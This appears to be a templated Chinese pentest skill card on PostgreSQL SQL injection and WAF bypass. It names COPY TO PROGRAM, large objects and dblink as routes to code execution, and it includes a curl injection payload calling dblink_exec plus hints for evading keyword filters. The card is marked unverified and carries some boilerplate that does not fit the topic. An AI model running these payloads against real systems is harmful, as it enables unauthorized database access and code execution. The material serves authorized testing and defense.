---
title: "SQL 注入：PostgreSQL 特有面"
severity: critical
product: ""
versions: ""
ports: ""
keywords: "sql,注入,postgresql,特有面,next-gen,appsec,sqli-postgres-bypass,md,特有面｜web应用安全·绕过阶段｜sql,——,过滤,waf,绕过"
entry: "- 绕过后行为与直接利用一致，记录 WAF 拦截特征"
verified: false
sources: "HACKSEEK · next-gen/appsec/sqli-postgres-bypass.md"
---

# SQL 注入：PostgreSQL 特有面

> 域：Web应用安全 · 阶段：绕过 · 难度：高阶
> 定位：SQL 注入：PostgreSQL 特有面 —— 过滤/WAF 绕过

## 目标与场景
PG 的 COPY TO PROGRAM/大对象/扩展是 RCE 与取数特色通道。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# 非 superuser：dblink 回环扩展 / lo_import 导出
curl -s "http://target/item?id=1 AND (SELECT dblink_exec('dbname=x port=5432','select 1'))>''"
# 关键字过滤：chr() 拼接 / $$dollar-quoted$$
```

## 验证方法
- 绕过后行为与直接利用一致，记录 WAF 拦截特征

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：sqli-postgres
- 用 skill_search 检索：bypass
- 用 skill_search 检索：WAF
